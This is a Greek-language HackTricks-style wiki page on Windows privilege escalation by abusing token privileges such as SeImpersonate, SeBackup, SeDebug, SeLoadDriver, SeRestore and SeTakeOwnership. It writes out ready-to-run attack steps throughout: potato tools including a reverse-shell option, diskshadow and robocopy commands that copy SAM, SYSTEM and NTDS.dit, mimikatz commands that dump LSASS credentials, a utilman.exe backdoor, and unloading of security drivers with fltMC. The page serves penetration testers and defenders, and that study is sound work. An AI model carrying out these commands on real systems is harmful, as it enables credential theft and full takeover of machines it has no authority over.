# <span class="translation-source-anchor" id="abusing-tokens"></span>Κατάχρηση Tokens

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Διακριτικά πρόσβασης

Αν **δεν ξέρεις τι είναι τα Windows Access Tokens** , διάβασε αυτή τη σελίδα πριν συνεχίσεις:


{{#ref}}
access-tokens.md
{{#endref}}

**Ίσως μπορέσεις να κλιμακώσεις τα προνόμιά σου καταχρώμενος tokens που ήδη διαθέτεις.**

### SeImpersonatePrivilege

Αυτό το προνόμιο επιτρέπει σε μια διεργασία να υποδύεται (αλλά όχι να δημιουργεί) ένα token, όταν μπορεί να αποκτήσει μια λαβή προς αυτό. Ένα προνομιούχο token μπορεί να αποκτηθεί από μια υπηρεσία των Windows (DCOM), εξαναγκάζοντάς την να πραγματοποιήσει έλεγχο ταυτότητας NTLM προς ένα exploit, επιτρέποντας στη συνέχεια την εκτέλεση μιας διεργασίας με προνόμια SYSTEM.<sup>[[2]](#references)</sup> Αυτό το πρωτόγονο μπορεί να αξιοποιηθεί με εργαλεία όπως το [JuicyPotato](https://github.com/ohpe/juicy-potato), το [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (το οποίο απαιτεί να είναι απενεργοποιημένο το WinRM), το [SweetPotato](https://github.com/CCob/SweetPotato) και το [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Μια διαδικτυακή εφαρμογή που ακούει μόνο στη loopback διεύθυνση μπορεί να αποτελέσει ξεχωριστό στοιχείο εξαναγκασμού, αν ένας τοπικός χρήστης μπορεί να προσπελάσει ένα πιστοποιημένο τελικό σημείο που υποβάλλει αίτημα σε URL της επιλογής του καλούντος, χρησιμοποιώντας ταυτότητα με υψηλότερα προνόμια. Εξέτασε την εξουσιοδότηση και τους περιορισμούς URL του τελικού σημείου, την πραγματική ταυτότητα του εξερχόμενου προγράμματος-πελάτη και τη συμπεριφορά ελέγχου ταυτότητάς του, καθώς και το αν μπορεί να συνδεθεί σε έναν ακροατή που ελέγχεται από τον χρήστη με τα χαμηλότερα προνόμια. Ένα ενεργοποιημένο `SeImpersonatePrivilege`, ένας ακροατής IIS ή μια παράμετρος ανάκτησης URL από μόνα τους δεν αποδεικνύουν την ύπαρξη προνομιούχου token ή διαδρομής κλιμάκωσης προνομίων. Η εξέταση πρέπει να παραμείνει παθητική· μην υποβάλλεις αιτήματα εξαναγκασμού κατά την απαρίθμηση. Δες την τεκμηρίωση της Microsoft για την [πλαστοπροσωπία προγράμματος-πελάτη](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) και την [ταυτότητα χώρου συγκέντρωσης εφαρμογών IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Σύγχρονες σημειώσεις για χειριστές:

- **Το JuicyPotato είναι παρωχημένο**: στα Windows 10 1809+/Server 2019+, προτίμησε τα **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, ή το **PrintSpoofer** , ανάλογα με το ποια διεπαφή RPC/COM είναι ακόμη προσβάσιμη.
- Αν παραβίασες μια υπηρεσία που εκτελείται ως **`LOCAL SERVICE`** ή **`NETWORK SERVICE`** και το `whoami /priv` εμφανίζει ένα **φιλτραρισμένο token** χωρίς `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, ανάκτησε πρώτα το **προεπιλεγμένο σύνολο προνομίων** του λογαριασμού (για παράδειγμα, με το **FullPowers**) και δοκίμασε ξανά στη συνέχεια την οικογένεια εργαλείων potato.<sup>[[3]](#references)</sup>
- Ορισμένα νεότερα forks είναι πιο εύχρηστα για χειριστές σε σχέση με τα αρχικά εργαλεία. Για παράδειγμα, το **SigmaPotato** προσθέτει εκτέλεση μέσω reflection/στη μνήμη και συμβατότητα με σύγχρονα Windows, ενώ το **PrintNotifyPotato** καταχράται την υπηρεσία COM PrintNotify και είναι συχνά χρήσιμο όταν η κλασική διαδρομή μέσω Spooler είναι απενεργοποιημένη.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Είναι πολύ παρόμοιο με το **SeImpersonatePrivilege** και χρησιμοποιεί την **ίδια μέθοδο** για την απόκτηση προνομιούχου token.\
Στη συνέχεια, αυτό το προνόμιο επιτρέπει την **ανάθεση ενός κύριου token** σε μια νέα ή σε ανασταλμένη διεργασία. Με το προνομιούχο token πλαστοπροσωπίας μπορείς να παράγεις ένα κύριο token (DuplicateTokenEx).\
Με το διακριτικό πρόσβασης, μπορείτε να δημιουργήσετε μια **νέα διεργασία** με την «CreateProcessAsUser» ή να δημιουργήσετε μια διεργασία σε αναστολή και να **ορίσετε το διακριτικό πρόσβασης** (γενικά, δεν μπορείτε να τροποποιήσετε το κύριο διακριτικό πρόσβασης μιας διεργασίας που εκτελείται).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Αν έχετε ενεργοποιήσει αυτό το διακριτικό, μπορείτε να χρησιμοποιήσετε το **KERB_S4U_LOGON** για να αποκτήσετε ένα **διακριτικό πρόσβασης πλαστοπροσωπίας** για οποιονδήποτε άλλο χρήστη χωρίς να γνωρίζετε τα διαπιστευτήριά του, να **προσθέσετε μια αυθαίρετη ομάδα** (διαχειριστές) στο διακριτικό πρόσβασης, να ορίσετε το **επίπεδο ακεραιότητας** του διακριτικού πρόσβασης σε «**μέσο**» και να αντιστοιχίσετε αυτό το διακριτικό πρόσβασης στο **τρέχον νήμα** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Με αυτό το προνόμιο, το σύστημα παρέχει **πρόσβαση ανάγνωσης σε όλα τα αρχεία** (περιορισμένη σε λειτουργίες ανάγνωσης). Χρησιμοποιείται για την **ανάγνωση των κατακερματισμών κωδικών πρόσβασης των τοπικών λογαριασμών Administrator** από το μητρώο. Στη συνέχεια, μπορούν να χρησιμοποιηθούν εργαλεία όπως το «**psexec**» ή το «**wmiexec**» με τον κατακερματισμό (τεχνική Pass-the-Hash). Ωστόσο, αυτή η τεχνική αποτυγχάνει σε δύο περιπτώσεις: όταν ο λογαριασμός Local Administrator είναι απενεργοποιημένος ή όταν εφαρμόζεται πολιτική που αφαιρεί τα δικαιώματα διαχείρισης από τους Local Administrators που συνδέονται απομακρυσμένα.<sup>[[2]](#references)</sup>\
Στην πράξη, η πιο αξιόπιστη ενσωματωμένη διαδικασία είναι συνήθως **VSS + `robocopy /b`**: δημιουργήστε ή εκθέστε ένα στιγμιότυπο σκιώδους αντιγράφου και, στη συνέχεια, αντιγράψτε τα `SAM`/`SYSTEM` ή το `NTDS.dit` σε **λειτουργία δημιουργίας αντιγράφων ασφαλείας**, παρακάμπτοντας τους ACL των αρχείων.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Μπορείτε να **καταχραστείτε αυτό το προνόμιο** με:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- ακολουθώντας τον **IppSec** στο [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Ή όπως εξηγείται στην ενότητα **κλιμάκωση προνομίων με τους Backup Operators** του:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Αυτό το προνόμιο παρέχει **πρόσβαση εγγραφής** σε οποιοδήποτε αρχείο συστήματος, ανεξάρτητα από τη λίστα ελέγχου πρόσβασης (ACL) του αρχείου. Ανοίγει πολλές δυνατότητες κλιμάκωσης προνομίων, όπως τη δυνατότητα **τροποποίησης υπηρεσιών**, την εκτέλεση DLL Hijacking και τον ορισμό **προγραμμάτων εντοπισμού σφαλμάτων** μέσω των Image File Execution Options, μεταξύ άλλων τεχνικών.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

Το SeCreateTokenPrivilege είναι ένα ισχυρό δικαίωμα, ιδιαίτερα χρήσιμο όταν ένας χρήστης έχει τη δυνατότητα να πλαστοπροσωπεί διακριτικά πρόσβασης, αλλά και όταν δεν διαθέτει το SeImpersonatePrivilege. Αυτή η δυνατότητα εξαρτάται από τη δυνατότητα πλαστοπροσωπίας ενός διακριτικού πρόσβασης που αντιπροσωπεύει τον ίδιο χρήστη και του οποίου το επίπεδο ακεραιότητας δεν υπερβαίνει εκείνο της τρέχουσας διεργασίας.<sup>[[2]](#references)</sup>

**Βασικά σημεία:**

- **Πλαστοπροσωπία χωρίς SeImpersonatePrivilege:** Είναι δυνατό να αξιοποιηθεί το SeCreateTokenPrivilege για EoP μέσω πλαστοπροσωπίας διακριτικών πρόσβασης υπό συγκεκριμένες συνθήκες.
- **Προϋποθέσεις για την πλαστοπροσωπία διακριτικών πρόσβασης:** Για να επιτύχει η πλαστοπροσωπία, το διακριτικό πρόσβασης-στόχος πρέπει να ανήκει στον ίδιο χρήστη και να έχει επίπεδο ακεραιότητας μικρότερο ή ίσο με το επίπεδο ακεραιότητας της διεργασίας που επιχειρεί την πλαστοπροσωπία.
- **Δημιουργία και τροποποίηση διακριτικών πρόσβασης πλαστοπροσωπίας:** Οι χρήστες μπορούν να δημιουργήσουν ένα διακριτικό πρόσβασης πλαστοπροσωπίας και να το ενισχύσουν προσθέτοντας το SID (αναγνωριστικό ασφαλείας) μιας προνομιούχας ομάδας.

### SeLoadDriverPrivilege

Αυτό το προνόμιο επιτρέπει σε μια διεργασία να **φορτώνει και να καταργεί προγράμματα οδήγησης συσκευών** , δημιουργώντας μια καταχώριση μητρώου με συγκεκριμένες τιμές `ImagePath` και `Type`. Καθώς η άμεση πρόσβαση εγγραφής στο `HKLM` (HKEY_LOCAL_MACHINE) είναι περιορισμένη, μπορεί να χρησιμοποιηθεί αντ’ αυτού το `HKCU` (HKEY_CURRENT_USER). Ωστόσο, απαιτείται μια συγκεκριμένη διαδρομή, ώστε ο πυρήνας να αναγνωρίσει την καταχώριση `HKCU` ως διαμόρφωση προγράμματος οδήγησης.<sup>[[2]](#references)</sup>

Σήμερα, η συνήθης επιθετική χρήση είναι το **BYOVD** (φέρτε το δικό σας ευάλωτο πρόγραμμα οδήγησης): φορτώνεται ένα **υπογεγραμμένο αλλά ευάλωτο** πρόγραμμα οδήγησης πυρήνα και στη συνέχεια χρησιμοποιούνται τα IOCTL του για την απενεργοποίηση προστασιών ή την επίτευξη εκτέλεσης κώδικα στον πυρήνα. Λάβετε υπόψη ότι σε πρόσφατες εκδόσεις των Windows 11/Server, η **λίστα αποκλεισμού ευάλωτων προγραμμάτων οδήγησης της Microsoft** ή/και το **HVCI/Memory Integrity** συχνά εμποδίζουν παλαιότερες δημόσιες μεθόδους, οπότε τα κλασικά παραδείγματα τύπου `szkg64.sys` δεν είναι πλέον αξιόπιστα σε όλες τις περιπτώσεις.

Αυτή η διαδρομή είναι `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, όπου το `<RID>` είναι το Σχετικό Αναγνωριστικό του τρέχοντος χρήστη. Μέσα στο `HKCU`, πρέπει να δημιουργηθεί ολόκληρη αυτή η διαδρομή και να οριστούν δύο τιμές:<sup>[[2]](#references)</sup>

- `ImagePath`, δηλαδή η διαδρομή προς το δυαδικό αρχείο που θα εκτελεστεί
- `Type`, με τιμή `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Βήματα:**

1. Χρησιμοποιήστε το `HKCU` αντί για το `HKLM`, λόγω του περιορισμού στην πρόσβαση εγγραφής.
2. Δημιουργήστε τη διαδρομή `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` μέσα στο `HKCU`, όπου το `<RID>` αντιστοιχεί στο Σχετικό Αναγνωριστικό του τρέχοντος χρήστη.
3. Ορίστε το `ImagePath` στη διαδρομή εκτέλεσης του δυαδικού αρχείου.
4. Ορίστε το `Type` ως `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Περισσότεροι τρόποι κατάχρησης αυτού του προνομίου στο [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Αυτό είναι παρόμοιο με το **SeRestorePrivilege**. Η κύρια λειτουργία του επιτρέπει σε μια διεργασία να **αναλάβει την κυριότητα ενός αντικειμένου**, παρακάμπτοντας την απαίτηση για ρητή διακριτική πρόσβαση μέσω της παροχής δικαιωμάτων WRITE_OWNER. Η διαδικασία περιλαμβάνει πρώτα την ανάληψη της κυριότητας του επιθυμητού κλειδιού μητρώου για σκοπούς εγγραφής και, στη συνέχεια, την τροποποίηση του DACL ώστε να επιτρέπονται οι εγγραφές.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Αυτό το προνόμιο επιτρέπει την **αποσφαλμάτωση άλλων διεργασιών**, συμπεριλαμβανομένης της ανάγνωσης και της εγγραφής στη μνήμη τους. Με αυτό το προνόμιο μπορούν να χρησιμοποιηθούν διάφορες στρατηγικές εισαγωγής στη μνήμη, οι οποίες είναι ικανές να παρακάμπτουν τις περισσότερες λύσεις προστασίας από ιούς και αποτροπής εισβολών σε κεντρικούς υπολογιστές.<sup>[[2]](#references)</sup>

Στα σύγχρονα Windows, να θυμάστε ότι το `SeDebugPrivilege` συνήθως αρκεί για το άνοιγμα **μη προστατευμένων διεργασιών SYSTEM** και την αντιγραφή των διακριτικών τους, αλλά **δεν** εγγυάται ότι μπορείτε να αποκτήσετε πρόσβαση στο **LSASS**. Αν είναι ενεργοποιημένο το **RunAsPPL / LSA Protection** , οι μη προστατευμένες διεργασίες δεν μπορούν να διαβάσουν ή να εισαγάγουν κώδικα στο LSASS, ακόμη κι αν υπάρχει το `SeDebugPrivilege`. Σε αυτή την περίπτωση, κλέψτε ένα διακριτικό από άλλη μη PPL διεργασία SYSTEM ή συνδυάστε την τεχνική με παράκαμψη PPL/BYOVD, αντί να υποθέτετε ότι θα λειτουργήσει το `procdump`. Για ένα πλήρες παράδειγμα αντιγραφής διακριτικού με χρήση των `SeDebugPrivilege` + `SeImpersonatePrivilege`, δείτε [αυτή τη σελίδα](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Απόρριψη μνήμης

Μπορείτε να χρησιμοποιήσετε το [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) από τη [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) για να **καταγράψετε τη μνήμη μιας διεργασίας**. Συγκεκριμένα, αυτό μπορεί να ισχύει για τη διεργασία **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)), η οποία είναι υπεύθυνη για την αποθήκευση των διαπιστευτηρίων χρήστη μόλις ένας χρήστης συνδεθεί με επιτυχία σε ένα σύστημα.

Στη συνέχεια, μπορείτε να φορτώσετε αυτό το dump στο mimikatz για να αποκτήσετε κωδικούς πρόσβασης:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Ένα προηγουμένως αποθηκευμένο, αναγνώσιμο dump του LSASS ενδέχεται να είναι διαθέσιμο, ακόμη κι αν ο τρέχων λογαριασμός δεν έχει δικαίωμα λήψης του ζωντανού προστατευμένου process. Αντιμετωπίστε ένα αρχείο dump ή ένα αρχείο με παρόμοιο όνομα μόνο ως ένδειξη: επαληθεύστε την πρόσβαση και τα περιεχόμενά του και, στη συνέχεια, αξιολογήστε αν τα διαπιστευτήρια που ανακτήθηκαν εξακολουθούν να είναι έγκυρα και παρέχουν περιβάλλον με υψηλότερα προνόμια. Τα ονόματα αρχείων από μόνα τους δεν αποδεικνύουν ότι ένα αρχείο περιέχει dump ή ότι τα διαπιστευτήρια μπορούν να επαναχρησιμοποιηθούν.

#### <span class="translation-source-anchor" id="rce"></span>Απομακρυσμένη εκτέλεση κώδικα (RCE)

Αν θέλετε να αποκτήσετε ένα κέλυφος `NT SYSTEM`, μπορείτε να χρησιμοποιήσετε:

- [**Εκμετάλλευση του SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC για το SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (Σενάριο PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Αυτό το δικαίωμα (Εκτέλεση εργασιών συντήρησης τόμων) μπορεί να υποστηρίξει προνομιούχες λειτουργίες τόμων, αλλά από μόνο του δεν εγγυάται λαβή πρόσβασης σε ακατέργαστο τόμο με δυνατότητα ανάγνωσης ή αυθαίρετη πρόσβαση σε αρχεία. Οι ACL συσκευών, η κατάσταση του διακριτικού πρόσβασης, η έκδοση των Windows και η ζητούμενη λειτουργία εξακολουθούν να έχουν σημασία. Μια επιτρεπόμενη λειτουργία ελέγχου τόμου μπορεί αντί γι’ αυτό να αλλάξει τις ACL του συστήματος αρχείων· πρόκειται για ενέργεια που τροποποιεί δεδομένα και μπορεί να επηρεάσει ολόκληρο τον τόμο. Σε έναν κεντρικό υπολογιστή CA, η κατάχρηση πιστοποιητικών απαιτεί επίσης πρόσβαση σε αξιοποιήσιμο υλικό ιδιωτικού κλειδιού, ενώ τα αρχεία που προστατεύονται με EFS εξακολουθούν να απαιτούν εξουσιοδοτημένο κλειδί αποκρυπτογράφησης ή ανάκτησης. Δείτε τις λεπτομερείς προϋποθέσεις παρακάτω.<sup>[[5]](#references)</sup>

Δείτε λεπτομερείς τεχνικές και μέτρα μετριασμού:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Έλεγχος προνομίων

```
whoami /priv
```

Τα **διακριτικά πρόσβασης που εμφανίζονται ως Disabled** μπορούν συνήθως να ενεργοποιηθούν, επομένως συχνά μπορείτε να καταχραστείτε τόσο τα προνόμια _Enabled_ όσο και τα _Disabled_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Ενεργοποίηση όλων των διακριτικών πρόσβασης

Αν έχετε απενεργοποιημένα προνόμια, μπορείτε να χρησιμοποιήσετε το script [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) για να ενεργοποιήσετε όλα τα διακριτικά πρόσβασης:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Ή το **script** που είναι ενσωματωμένο σε αυτήν την [**ανάρτηση**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Πίνακας

Πλήρης συνοπτικός οδηγός για τα προνόμια διακριτικών στο [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin)· παρακάτω αναφέρονται μόνο άμεσοι τρόποι αξιοποίησης του προνομίου για απόκτηση συνεδρίας διαχειριστή ή ανάγνωση ευαίσθητων αρχείων.<sup>[[1]](#references)</sup>

| Προνόμιο                  | Επιπτώσεις      | Εργαλείο                    | Διαδρομή εκτέλεσης                                                                                                                                                                                                                                                                                                                                     | Παρατηρήσεις                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Διαχειριστής**_ | Εργαλείο τρίτου κατασκευαστή          | _«Θα επέτρεπε σε έναν χρήστη να μιμηθεί διακριτικά και να κλιμακώσει τα προνόμιά του σε επίπεδο συστήματος NT, χρησιμοποιώντας εργαλεία όπως τα potato.exe, rottenpotato.exe και juicypotato.exe»_                                                                                                                                                                                                      | Ευχαριστώ τον [Aurélien Chalot](https://twitter.com/Defte_) για την ενημέρωση. Σύντομα θα προσπαθήσω να το διατυπώσω ξανά σε πιο πρακτική μορφή.                                                                                                                                                                                         |
| **`SeBackup`**             | **Απειλή**  | _**Ενσωματωμένες εντολές**_ | Διαβάστε ευαίσθητα αρχεία με το `robocopy /b` ή με ειδικά βοηθητικά εργαλεία αντιγραφής που υποστηρίζουν το SeBackup.                                                                                                                                                                                                                                                                 | <p>- Ιδανικό για τα `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` και μερικές φορές το `%WINDIR%\MEMORY.DMP`.<br><br>- Το `robocopy` είναι πρακτικό, αλλά τα ειδικά cmdlet/API του SeBackup προσφέρουν συχνά μεγαλύτερη ευελιξία για κλειδωμένα ή ανοιχτά αρχεία.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Διαχειριστής**_ | Εργαλείο τρίτου κατασκευαστή          | Δημιουργήστε αυθαίρετο διακριτικό, με δικαιώματα τοπικού διαχειριστή, χρησιμοποιώντας το `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Διαχειριστής**_ | **PowerShell**          | Αντιγράψτε ένα **μη προστατευμένο από PPL** διακριτικό SYSTEM ή κάντε αποτύπωση μνήμης από μη προστατευμένη διεργασία.                                                                                                                                                                                                                                                                 | <p>Η αποτύπωση της μνήμης του LSASS συνήθως αποκλείεται όταν είναι ενεργοποιημένη η προστασία RunAsPPL/LSA.</p><p>Το σενάριο βρίσκεται στο [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Διαχειριστής**_ | Εργαλείο τρίτου κατασκευαστή          | Χρησιμοποιήστε την **οικογένεια Potato** / πλαστοπροσωπία μέσω επώνυμου σωλήνα για να εκκινήσετε διεργασία ως SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` κ.λπ.).                                                                                                                                                                                    | <p>Πιο πρακτικό σε λογαριασμούς υπηρεσιών, όπως IIS APPPOOL, MSSQL, προγραμματισμένες εργασίες ή οποιοδήποτε περιβάλλον διαθέτει ήδη το `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Διαχειριστής**_ | Εργαλείο τρίτου κατασκευαστή          | <p>1. Φορτώστε ένα υπογεγραμμένο αλλά ευάλωτο πρόγραμμα οδήγησης πυρήνα (BYOVD)<br>2. Χρησιμοποιήστε τα IOCTL του προγράμματος οδήγησης για πρόσβαση ανάγνωσης/εγγραφής στον πυρήνα, απενεργοποίηση εργαλείων ασφαλείας ή κλιμάκωση δικαιωμάτων σε SYSTEM<br><br>Εναλλακτικά, το προνόμιο μπορεί να χρησιμοποιηθεί για την κατάργηση της φόρτωσης προγραμμάτων οδήγησης που σχετίζονται με την ασφάλεια με την ενσωματωμένη εντολή `fltMC`, π.χ. `fltMC sysmondrv`</p>                     | <p>Παλαιότερα δημόσια προγράμματα οδήγησης, όπως το `szkg64.sys`, αποκλείονται ολοένα και συχνότερα στα σύγχρονα Windows από τη λίστα αποκλεισμού ευάλωτων προγραμμάτων οδήγησης / το HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Διαχειριστής**_ | **PowerShell**          | <p>1. Εκκινήστε το PowerShell/ISE με ενεργό το προνόμιο SeRestore.<br>2. Ενεργοποιήστε το προνόμιο με την εντολή <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Μετονομάστε το utilman.exe σε utilman.old<br>4. Μετονομάστε το cmd.exe σε utilman.exe<br>5. Κλειδώστε την κονσόλα και πατήστε Win+U</p> | <p>Η επίθεση ενδέχεται να εντοπιστεί από κάποιο λογισμικό προστασίας από ιούς.</p><p>Εναλλακτική μέθοδος είναι η αντικατάσταση των δυαδικών αρχείων υπηρεσιών που είναι αποθηκευμένα στο «Program Files» με χρήση του ίδιου προνομίου</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Διαχειριστής**_ | _**Ενσωματωμένες εντολές**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Μετονομάστε το cmd.exe σε utilman.exe<br>4. Κλειδώστε την κονσόλα και πατήστε Win+U</p>                                                                                                                                       | <p>Η επίθεση ενδέχεται να εντοπιστεί από κάποιο λογισμικό προστασίας από ιούς.</p><p>Εναλλακτική μέθοδος είναι η αντικατάσταση των δυαδικών αρχείων υπηρεσιών που είναι αποθηκευμένα στο «Program Files» με χρήση του ίδιου προνομίου.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Διαχειριστής**_ | Εργαλείο τρίτου κατασκευαστή          | <p>Χειριστείτε τα διακριτικά πρόσβασης ώστε να συμπεριλαμβάνουν δικαιώματα τοπικού διαχειριστή. Ενδέχεται να απαιτείται το SeImpersonate.</p><p>Χρειάζεται επαλήθευση.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [gtworek/Priv2Admin - διαδρομές εκμετάλλευσης από προνόμια Windows σε δικαιώματα διαχειριστή](https://github.com/gtworek/Priv2Admin)
- [2] [Κατάχρηση προνομίων διακριτικών πρόσβασης για LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Δώσε μου πίσω τα προνόμιά μου! Σε παρακαλώ;](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (η λειτουργία δημιουργίας αντιγράφων ασφαλείας `/b` παρακάμπτει τους ελέγχους ACL αρχείων/φακέλων)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Εκτέλεση εργασιών συντήρησης τόμων (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → εξαγωγή κλειδιού CA → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
